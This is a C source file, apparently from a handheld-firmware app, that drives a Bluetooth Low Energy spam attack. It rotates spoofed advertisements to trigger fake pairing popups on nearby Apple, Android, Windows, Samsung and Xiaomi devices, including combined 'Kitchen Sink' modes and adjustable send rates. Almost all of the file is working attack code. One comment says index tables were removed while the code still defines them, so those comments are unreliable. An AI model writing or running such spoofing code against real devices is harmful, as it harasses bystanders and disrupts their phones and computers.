#include "../ble_spam_app.h"
#include "../ble_spam_hal.h"
#include "../ble_spam_payloads.h"
#include "../views/ble_spam_view.h"

#include <esp_log.h>
#include <esp_timer.h>
#include <string.h>

#define TAG BLE_SPAM_LOG_TAG

static const char* attack_short_names[] = {
    [BleSpamAttackAppleDevice] = "Apple Device",
    [BleSpamAttackAppleAction] = "Apple Action",
    [BleSpamAttackAppleNotYourDevice] = "Apple NYD",
    [BleSpamAttackFastPair] = "FastPair",
    [BleSpamAttackSwiftPair] = "SwiftPair",
    [BleSpamAttackSamsungBuds] = "Samsung Buds",
    [BleSpamAttackSamsungWatch] = "Samsung Watch",
    [BleSpamAttackXiaomi] = "Xiaomi",
    [BleSpamAttackPairSpam] = "Pair Spam",
    [BleSpamAttackPairSpamRickroll] = "Pair Spam Rickroll",
    [BleSpamAttackPairSpamCustom] = "Pair Spam Custom",
    [BleSpamAttackGoogleSink] = "Google Sink",
    [BleSpamAttackKitchenSink] = "Kitchen Sink",
    [BleSpamAttackAppleSink] = "Apple All-In-One",
};

/* Apple sink: the same step scheme as the Kitchen Sink (family = step % COUNT,
 * item = step / COUNT), limited to the Apple payloads ble_spam_payloads.h
 * actually carries: the ProximityPair popup, the NearbyAction modal and the
 * Not-Your-Device popup. The proximity list is split per product line with
 * index tables, so AirPods and AirTag get a guaranteed slot instead of waiting
 * behind the whole list. */
enum {
    AppleSinkAirPods,
    AppleSinkAirTag,
    AppleSinkBeats,
    AppleSinkAction,
    AppleSinkNotYourDevice,
    AppleSinkFamilyCount,
};

static const uint8_t apple_sink_airpods[] = {0, 1, 2, 3, 4, 5, 8, 12, 13, 14};
static const uint8_t apple_sink_airtag[] = {10, 11};
static const uint8_t apple_sink_beats[] = {
    6, 7, 9, 15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26,
};

/* Device -> Action -> NotYourDevice, driven directly from apple_devices[]. The
 * per-product-line index tables and the family counts were only needed by the old
 * split rotation; they are gone rather than left as unused constants. */

/* The full proximity list must still cover apple_devices[] exactly: a changed
 * payload list would otherwise leave a device without a popup, silently. */
_Static_assert(
    APPLE_DEVICE_COUNT == sizeof(apple_sink_airpods) + sizeof(apple_sink_airtag) +
                             sizeof(apple_sink_beats),
    "apple_devices and the Apple sink coverage list no longer match");

// Kitchen Sink rotation: one slot per brand family that ble_spam_payloads.h
// actually carries. Reuses the existing payload arrays -- no copies, no new
// buffers. The step counter is app->current_index: family = step % COUNT,
// position inside that family = step / COUNT (so each family walks its own
// list once per full rotation and no extra state is needed).
typedef struct {
    const char* brand;
    uint16_t count;
} BleSpamSinkFamily;

static const BleSpamSinkFamily sink_families[] = {
    {"Apple", APPLE_DEVICE_COUNT},
    {"Apple Action", APPLE_ACTION_COUNT},
    {"Apple NYD", APPLE_DEVICE_COUNT},
    {"Google FastPair", FASTPAIR_MODEL_COUNT},
    {"Microsoft SwiftPair", SWIFTPAIR_NAME_COUNT + SWIFTPAIR_HEADPHONE_COUNT},
    {"Samsung Buds", SAMSUNG_BUDS_COUNT},
    {"Samsung Watch", SAMSUNG_WATCH_COUNT},
    {"Xiaomi", 1},
    /* The pair-spam payloads existed as their own attacks but the sink never
     * rotated them, so a Kitchen Sink sweep skipped the two most generic
     * broadcast shapes of all. */
    {"Pair Spam", PAIR_SPAM_DEVICE_COUNT},
    {"Pair Rickroll", PAIR_SPAM_RICKROLL_COUNT},
};

#define SINK_FAMILY_COUNT (sizeof(sink_families) / sizeof(sink_families[0]))

/* Google Sink: every Google-branded payload as one rotation, the way the Kitchen
 * Sink rotates a family per slot. Fast Pair models dominate, then the generic
 * Google pair-spam names -- one menu row, one brand, instead of three. */
static const BleSpamSinkFamily google_sink_families[] = {
    {"Google Fast Pair", FASTPAIR_MODEL_COUNT},
    {"Google Pair", PAIR_SPAM_DEVICE_COUNT},
};
#define GOOGLE_SINK_FAMILY_COUNT \
    (sizeof(google_sink_families) / sizeof(google_sink_families[0]))

static const uint32_t speed_steps[] = {50, 100, 150, 200, 300, 500};
#define SPEED_STEP_COUNT (sizeof(speed_steps) / sizeof(speed_steps[0]))

static FuriThread* s_spam_thread = NULL;

static uint8_t build_next_payload(BleSpamApp* app, uint8_t* buf) {
    uint8_t len = 0;
    const char* name = "";

    switch(app->attack_type) {
    case BleSpamAttackAppleDevice: {
        uint16_t idx = app->current_index % APPLE_DEVICE_COUNT;
        name = apple_devices[idx].name;
        len = ble_spam_build_apple_proximity(buf, apple_devices[idx].device_id);
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackAppleAction: {
        uint16_t idx = app->current_index % APPLE_ACTION_COUNT;
        name = apple_actions[idx].name;
        len = ble_spam_build_apple_nearby_action(buf, apple_actions[idx].action_id, apple_actions[idx].flags);
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackAppleNotYourDevice: {
        uint16_t idx = app->current_index % APPLE_DEVICE_COUNT;
        name = apple_devices[idx].name;
        len = ble_spam_build_apple_not_your_device(buf, apple_devices[idx].device_id);
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackFastPair: {
        uint16_t idx = app->current_index % FASTPAIR_MODEL_COUNT;
        name = "FastPair";
        len = ble_spam_build_fastpair(buf, fastpair_models[idx]);
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackSwiftPair: {
        uint16_t total = SWIFTPAIR_NAME_COUNT + SWIFTPAIR_HEADPHONE_COUNT;
        uint16_t idx = app->current_index % total;
        if(idx < SWIFTPAIR_NAME_COUNT) {
            name = swiftpair_names[idx];
            len = ble_spam_build_swiftpair(buf, swiftpair_names[idx]);
        } else {
            uint16_t hp_idx = idx - SWIFTPAIR_NAME_COUNT;
            name = swiftpair_headphone_names[hp_idx];
            len = ble_spam_build_swiftpair_headphone(buf, swiftpair_headphone_names[hp_idx]);
        }
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackSamsungBuds: {
        uint16_t idx = app->current_index % SAMSUNG_BUDS_COUNT;
        name = samsung_buds[idx].name;
        len = ble_spam_build_samsung_buds(buf, samsung_buds[idx].r, samsung_buds[idx].g, samsung_buds[idx].b);
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackSamsungWatch: {
        uint16_t idx = app->current_index % SAMSUNG_WATCH_COUNT;
        name = samsung_watches[idx].name;
        len = ble_spam_build_samsung_watch(buf, samsung_watches[idx].watch_id);
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackXiaomi:
        name = "Xiaomi Device";
        len = ble_spam_build_xiaomi(buf);
        break;
    case BleSpamAttackPairSpam: {
        uint16_t idx = app->current_index % PAIR_SPAM_DEVICE_COUNT;
        name = pair_spam_device_names[idx];
        len = ble_spam_build_pair_spam(buf, pair_spam_device_names[idx]);
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackPairSpamRickroll: {
        uint16_t idx = app->current_index % PAIR_SPAM_RICKROLL_COUNT;
        name = pair_spam_rickroll_names[idx];
        len = ble_spam_build_pair_spam(buf, pair_spam_rickroll_names[idx]);
        app->current_index = idx + 1;
        break;
    }
    case BleSpamAttackPairSpamCustom: {
        name = app->custom_pair_name[0] ? app->custom_pair_name : "Pairable Device";
        len = ble_spam_build_pair_spam(buf, name);
        break;
    }
    case BleSpamAttackGoogleSink: {
        uint16_t step = app->current_index++;
        uint8_t fam = (uint8_t)(step % GOOGLE_SINK_FAMILY_COUNT);
        uint16_t idx = (uint16_t)((step / GOOGLE_SINK_FAMILY_COUNT) %
                                 google_sink_families[fam].count);
        name = google_sink_families[fam].brand;
        switch(fam) {
        case 0:
            len = ble_spam_build_fastpair(buf, fastpair_models[idx]);
            break;
        default:
            len = ble_spam_build_pair_spam(buf, pair_spam_device_names[idx]);
            break;
        }
        break;
    }
    case BleSpamAttackKitchenSink: {
        uint16_t step = app->current_index++;
        uint8_t fam = (uint8_t)(step % SINK_FAMILY_COUNT);
        const BleSpamSinkFamily* family = &sink_families[fam];
        uint16_t idx = (uint16_t)((step / SINK_FAMILY_COUNT) % family->count);
        name = family->brand;
        switch(fam) {
        case 0:
            len = ble_spam_build_apple_proximity(buf, apple_devices[idx].device_id);
            break;
        case 1:
            len = ble_spam_build_apple_nearby_action(
                buf, apple_actions[idx].action_id, apple_actions[idx].flags);
            break;
        case 2:
            len = ble_spam_build_apple_not_your_device(buf, apple_devices[idx].device_id);
            break;
        case 3:
            len = ble_spam_build_fastpair(buf, fastpair_models[idx]);
            break;
        case 4:
            if(idx < SWIFTPAIR_NAME_COUNT) {
                len = ble_spam_build_swiftpair(buf, swiftpair_names[idx]);
            } else {
                len = ble_spam_build_swiftpair_headphone(
                    buf, swiftpair_headphone_names[idx - SWIFTPAIR_NAME_COUNT]);
            }
            break;
        case 5:
            len = ble_spam_build_samsung_buds(
                buf, samsung_buds[idx].r, samsung_buds[idx].g, samsung_buds[idx].b);
            break;
        case 6:
            len = ble_spam_build_samsung_watch(buf, samsung_watches[idx].watch_id);
            break;
        case 8:
            len = ble_spam_build_pair_spam(buf, pair_spam_device_names[idx]);
            break;
        case 9:
            len = ble_spam_build_pair_spam(buf, pair_spam_rickroll_names[idx]);
            break;
        default:
            len = ble_spam_build_xiaomi(buf);
            break;
        }
        break;
    }
    case BleSpamAttackAppleSink: {
        /* Device -> Action -> NotYourDevice, then repeat: one Apple payload
         * shape per slot, in a fixed order, so all three families are seen
         * before any repeats instead of the split AirPods / AirTag / Beats
         * rotation that cycled the same shape twice in a row. */
        uint16_t step = app->current_index++;
        const uint8_t fam = (uint8_t)(step % 3u);
        const uint16_t idx = (uint16_t)((step / 3u) % APPLE_DEVICE_COUNT);
        const BleSpamAppleDevice* dev = &apple_devices[idx];
        if(fam == 1u) {
            const uint16_t ai = (uint16_t)(idx % APPLE_ACTION_COUNT);
            name = apple_actions[ai].name;
            len = ble_spam_build_apple_nearby_action(
                buf, apple_actions[ai].action_id, apple_actions[ai].flags);
        } else if(fam == 2u) {
            name = dev->name;
            len = ble_spam_build_apple_not_your_device(buf, dev->device_id);
        } else {
            name = dev->name;
            len = ble_spam_build_apple_proximity(buf, dev->device_id);
        }
        break;
    }
    default:
        break;
    }

    strncpy(app->current_device, name, sizeof(app->current_device) - 1);
    app->current_device[sizeof(app->current_device) - 1] = '\0';
    return len;
}

/* Families whose prompt comes from a device the phone may want to *pair with*:
 * Android's Fast Pair searcher and the Galaxy Wearable / Swift Pair stacks only
 * consider a connectable advertisement (connectability is how the phone knows it
 * can open a link and finish pairing), so those payloads keep ADV_IND. The Apple
 * continuity popups need no link at all, so they advertise ADV_NONCONN_IND: a
 * phone cannot connect, nothing competes for the single connection slot
 * (MAX_CONNECTIONS=1) and no peer can end the advertising instance. */
static bool spam_attack_needs_connection(BleSpamAttackType type) {
    switch(type) {
    case BleSpamAttackAppleDevice:
    case BleSpamAttackAppleAction:
    case BleSpamAttackAppleNotYourDevice:
    case BleSpamAttackAppleSink:
        return false;
    default:
        /* The sinks rotate Apple payloads together with the pair prompts, and
         * ADV_IND carries both. */
        return true;
    }
}

/* One advertising cycle: rotate the address, set the payload, advertise it.
 * Returns the radio verdict instead of a bool so the caller can show *why* a
 * payload was refused (no free connection slot, stack down, ...). */
static BleSpamHalResult spam_send_packet(BleSpamApp* app) {
    /* Stack buffer, nothing allocated per packet: build_next_payload() never
     * writes more than BLE_SPAM_ADV_DATA_MAX bytes (ble_spam_hal_adv_cycle()
     * rejects anything longer before it touches the radio). */
    uint8_t payload[BLE_SPAM_ADV_DATA_MAX];
    uint8_t len = build_next_payload(app, payload);

    BleSpamHalResult res =
        ble_spam_hal_adv_cycle(payload, len, spam_attack_needs_connection(app->attack_type));
    if(res != BleSpamHalOk) {
        ESP_LOGW(
            TAG,
            "adv refused: %s, len=%u, device='%s'",
            ble_spam_hal_result_text(res),
            (unsigned)len,
            app->current_device);
        return res;
    }

    /* The on-screen counter is the only evidence that spam is really
     * transmitting (no usable serial log), so only count a packet the radio
     * accepted. A refused packet used to keep incrementing it while nothing
     * left the antenna. */
    app->packet_count++;
    if(app->packet_count <= 3) {
        ESP_LOGI(TAG, "Cycle %lu: len=%d, device='%s'",
                 (unsigned long)app->packet_count, len, app->current_device);
    }
    return BleSpamHalOk;
}

static int32_t spam_thread_fn(void* arg);

static void spam_thread_start(BleSpamApp* app) {
    s_spam_thread = furi_thread_alloc();
    furi_thread_set_name(s_spam_thread, "BleSpam");
    furi_thread_set_stack_size(s_spam_thread, 4096);
    furi_thread_set_context(s_spam_thread, app);
    furi_thread_set_callback(s_spam_thread, spam_thread_fn);
    furi_thread_start(s_spam_thread);
}

static int32_t spam_thread_fn(void* arg) {
    BleSpamApp* app = arg;
    ESP_LOGI(TAG, "Spam thread started (attack=%d)", app->attack_type);

    while(app->running) {
        BleSpamHalResult res = spam_send_packet(app);
        if(res != BleSpamHalOk) {
            /* One attempt per packet and no retry loop: a refused start means
             * this payload cannot be advertised (a peer holds the one
             * connection slot, the stack went down, the controller refused
             * it). Stop and let the scene show the reason on its next tick,
             * instead of spinning HCI commands while the screen keeps
             * counting packets that never went out. */
            app->adv_error = res;
            app->running = false;
            break;
        }
        furi_delay_ms(app->delay_ms);
    }

    ble_spam_hal_stop_adv();
    ESP_LOGI(TAG, "Spam thread stopped, %lu packets", (unsigned long)app->packet_count);
    return 0;
}

static void spam_publish_status(BleSpamApp* app, bool with_attack_name);
static void spam_thread_reap(void);

void ble_spam_scene_running_on_enter(void* context) {
    BleSpamApp* app = context;
    /* Press -> first PDU, measured around the whole on_enter (HAL bring-up
     * included on a cold start, nothing on a prewarmed one). Shown on the
     * running screen: the number is the evidence that the start is quick. */
    uint32_t start_begin_us = (uint32_t)esp_timer_get_time();

    /* A previous attack that ended on a radio refusal left its thread handle
     * behind: reap it before a new one overwrites it. */
    spam_thread_reap();

    app->running = false;
    app->packet_count = 0;
    app->adv_error = BleSpamHalOk;
    /* Start every attack on the fastest step of the speed ladder (the user can
     * slow it down with Down). Not any lower: one payload now costs four
     * synchronous HCI commands (stop, set random address, set data, start) and
     * the controller repeats that payload once per 20 ms interval
     * (SPAM_ADV_ITVL), i.e. 2-3 advertising events per payload per channel.
     * Below the interval the next payload would replace the previous one
     * between two advertising events: the counter would climb while nothing
     * left the antenna.
     *
     * 100 ms for every mode: fast enough for a full family rotation inside the
     * target's scan window, and slower than the 50 ms setting that made the
     * payloads swap before a scanner could render them. */
    app->delay_ms = speed_steps[1];
    app->current_index = 0;
    app->current_device[0] = '\0';

    if(!ble_spam_hal_start()) {
        ESP_LOGE(TAG, "BLE HAL init failed");
        /* Do not navigate from inside on_enter: previous_scene() re-enters this
         * scene and retries the failed HAL start in a tight loop. Queue the
         * back-out and let the scene manager handle it after on_enter returns. */
        app->running = false;
        view_dispatcher_send_custom_event(
            app->view_dispatcher, BleSpamCustomEventRadioFailed);
        return;
    }

    // Fire the first packet right here instead of waiting for the thread and a
    // 250ms UI tick: the very first frame already shows "spamming" with the
    // payload name, and the first advertisement is already on air.
    BleSpamHalResult first = spam_send_packet(app);
    app->start_ms = ((uint32_t)esp_timer_get_time() - start_begin_us) / 1000;
    if(first != BleSpamHalOk) {
        /* Report the refusal on this frame instead of starting a thread that
         * cannot transmit: the screen shows the reason and stays on the
         * running view so the user sees it (OK retries). */
        app->adv_error = first;
    } else {
        app->running = true;
        spam_thread_start(app);
    }

    spam_publish_status(app, true);

    view_dispatcher_switch_to_view(app->view_dispatcher, BleSpamViewRunning);
}


/* Copy the attack state into the view model. Called from the GUI thread
 * (on_enter/tick/custom event) only: the spam thread never touches the view. */
static void spam_publish_status(BleSpamApp* app, bool with_attack_name) {
    BleSpamRunningModel* model = view_get_model(app->view_running);
    if(with_attack_name) {
        strncpy(
            model->attack_name,
            attack_short_names[app->attack_type],
            sizeof(model->attack_name) - 1);
        model->attack_name[sizeof(model->attack_name) - 1] = '\0';
    }
    strncpy(model->device_name, app->current_device, sizeof(model->device_name) - 1);
    model->device_name[sizeof(model->device_name) - 1] = '\0';
    model->packet_count = app->packet_count;
    model->delay_ms = app->delay_ms;
    model->start_ms = app->start_ms;
    model->running = app->running;
    /* Only a radio refusal has text: a healthy spam keeps the line free for
     * the start latency. */
    if(app->adv_error == BleSpamHalOk) {
        model->error[0] = '\0';
    } else {
        strncpy(
            model->error, ble_spam_hal_result_text(app->adv_error), sizeof(model->error) - 1);
        model->error[sizeof(model->error) - 1] = '\0';
    }
    view_commit_model(app->view_running, true);
}

/* Reap the spam thread from the GUI thread. The thread never joins itself;
 * on the failure path it has already left its loop, so the join is immediate. */
static void spam_thread_reap(void) {
    if(s_spam_thread) {
        furi_thread_join(s_spam_thread);
        furi_thread_free(s_spam_thread);
        s_spam_thread = NULL;
    }
}

/* Retry (or resume) after a refusal or a pause: send one packet now so the
 * very next frame shows whether the radio took it, then run the rotation. */
static bool spam_resume(BleSpamApp* app) {
    /* The refusal path left the old thread exited: reap it before starting a
     * new one so its handle (and 4 KB stack) is not overwritten. */
    spam_thread_reap();
    app->adv_error = BleSpamHalOk;
    BleSpamHalResult res = spam_send_packet(app);
    if(res != BleSpamHalOk) {
        app->adv_error = res;
        app->running = false;
        return false;
    }
    app->running = true;
    spam_thread_start(app);
    return true;
}

bool ble_spam_scene_running_on_event(void* context, SceneManagerEvent event) {
    BleSpamApp* app = context;
    bool consumed = false;

    if(event.type == SceneManagerEventTypeCustom) {
        if(event.event == BleSpamCustomEventRadioFailed) {
            scene_manager_previous_scene(app->scene_manager);
            return true;
        }
        if(event.event == BleSpamCustomEventToggle) {
            if(!app->running) {
                spam_resume(app);
            } else {
                app->running = false;
                spam_thread_reap();
            }
            // Reflect pause/resume on this frame instead of on the next tick.
            spam_publish_status(app, false);
            consumed = true;
        } else if(event.event == BleSpamCustomEventSpeedUp) {
            for(int i = SPEED_STEP_COUNT - 1; i >= 0; i--) {
                if(speed_steps[i] < app->delay_ms) {
                    app->delay_ms = speed_steps[i];
                    break;
                }
            }
            consumed = true;
        } else if(event.event == BleSpamCustomEventSpeedDown) {
            for(size_t i = 0; i < SPEED_STEP_COUNT; i++) {
                if(speed_steps[i] > app->delay_ms) {
                    app->delay_ms = speed_steps[i];
                    break;
                }
            }
            consumed = true;
        }
    } else if(event.type == SceneManagerEventTypeTick) {
        /* The spam thread also leaves on its own when the radio refuses a
         * payload: reap the handle here (the join returns immediately once it
         * has left) so a later retry does not overwrite it and leak its 4 KB
         * stack. */
        if(!app->running) spam_thread_reap();
        spam_publish_status(app, false);
    }

    return consumed;
}

void ble_spam_scene_running_on_exit(void* context) {
    BleSpamApp* app = context;

    if(app->running) {
        app->running = false;
    }
    /* Join even when the thread stopped itself on a radio refusal: leaving it
     * allocated here would leak its 4 KB stack on every failed attack. */
    spam_thread_reap();

    // Stop advertising but KEEP the controller up, so returning here for another
    // attack reuses it (no leak-prone init/deinit cycle). Full teardown happens
    // in scene_main on_enter when the user leaves the spam section entirely.
    ble_spam_hal_stop_adv();
}
